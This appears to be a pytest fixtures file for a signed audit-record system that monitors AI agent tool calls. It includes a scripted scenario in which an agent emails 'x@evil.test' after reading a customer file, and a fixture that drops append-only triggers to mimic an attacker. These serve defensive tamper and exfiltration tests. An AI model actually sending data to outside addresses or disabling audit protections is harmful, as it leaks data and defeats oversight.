"""Shared fixtures: a throwaway PKI and helpers that build real signed chains."""

from __future__ import annotations

import itertools
import sqlite3
import time
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from pathlib import Path

import pytest

from veritrace.pki import Identity, LocalCA, TrustStore
from veritrace.policy import Event, Policy, load_policy_file
from veritrace.record import RecordStore
from veritrace.record.approval import approval_event, sign_approval
from veritrace.record.recorder import Recorded, Recorder

ROOT = Path(__file__).resolve().parent.parent
EMAIL_POLICY = ROOT / "policies" / "email" / "no_exfiltration.policy"


@dataclass(frozen=True)
class World:
    """A CA plus one identity of each role, all trusted by ``trust``."""

    ca: LocalCA
    enforcer: Identity
    agent: Identity
    agent2: Identity
    approver: Identity
    tool: Identity
    trust: TrustStore


def make_world() -> World:
    ca = LocalCA.create()
    ids = {
        "enforcer": ca.issue("enforcer", "enforcer-1"),
        "agent": ca.issue("agent", "agent-1"),
        "agent2": ca.issue("agent", "agent-2"),
        "approver": ca.issue("approver", "approver-1"),
        "tool": ca.issue("tool", "adapter-1"),
    }
    trust = TrustStore(ca.certificate)
    for identity in ids.values():
        trust.add(identity.certificate)
    return World(ca, trust=trust, **ids)


@pytest.fixture(scope="session")
def world() -> World:
    return make_world()


@pytest.fixture(scope="session")
def email_policy() -> Policy:
    return load_policy_file(EMAIL_POLICY)


def make_clock(step_ms: int = 10) -> Callable[[], int]:
    """A deterministic clock starting now, so timestamps fall inside fresh certificates."""
    counter = itertools.count()
    base = int(time.time() * 1000)
    return lambda: base + next(counter) * step_ms


#: event digest -> signed approval body, so chain builders can store it beside the record.
ATTACHMENTS: dict[str, bytes] = {}


def standing_approval(world: World, action: str = "send_email") -> Event:
    """A signed standing approval as a monitor event."""
    now = int(time.time() * 1000)
    approval = sign_approval(
        {
            "action": action,
            "args": {},
            "request": None,
            "call": None,
            "approver_cert_id": world.approver.cert_id,
            "issued_at": now - 1_000,
            "expires_at": now + 600_000,
            "nonce": "ab" * 16,
        },
        world.approver,
    )
    event = approval_event(approval)
    ATTACHMENTS[event.digest()] = approval.canonical_bytes()
    return event


def scripted_events(world: World) -> list[tuple[Event, str]]:
    """A short email scenario with a mix of ALLOW and DENY, an approval, and two principals."""
    agent, approver = world.agent.cert_id, world.approver.cert_id
    return [
        (Event.tool_call("read_file", {"path": "customers/a.csv"}), agent),
        (Event.tool_call("send_email", {"to": "x@evil.test"}), agent),  # DENY
        (Event.tool_call("send_email", {"to": "bob@corp.example"}), agent),  # ALLOW
        (standing_approval(world), approver),
        (Event.tool_call("send_email", {"to": "x@evil.test"}), agent),  # ALLOW after approval
    ]


def build_chain(
    world: World,
    policy: Policy,
    path: Path,
    n: int | None = None,
    items: list[tuple[Event, str]] | None = None,
) -> list[Recorded]:
    """Record ``items`` (default: the scripted scenario, repeated up to ``n``) into ``path``."""
    base = items or scripted_events(world)
    count = n if n is not None else len(base)
    results: list[Recorded] = []
    with RecordStore(path) as store:
        recorder = Recorder(store, policy, world.enforcer, clock=make_clock())
        for i in range(count):
            event, principal = base[i % len(base)]
            results.append(
                recorder.record(event, principal, attachment=ATTACHMENTS.get(event.digest()))
            )
    return results


@pytest.fixture
def chain_path(tmp_path: Path, world: World, email_policy: Policy) -> Path:
    path = tmp_path / "records.db"
    build_chain(world, email_policy, path)
    return path


@pytest.fixture
def raw_db(chain_path: Path) -> Iterator[sqlite3.Connection]:
    """An attacker's view: a plain SQLite connection with the append-only triggers removed."""
    conn = sqlite3.connect(chain_path, isolation_level=None)
    conn.execute("DROP TRIGGER IF EXISTS records_no_update")
    conn.execute("DROP TRIGGER IF EXISTS records_no_delete")
    yield conn
    conn.close()
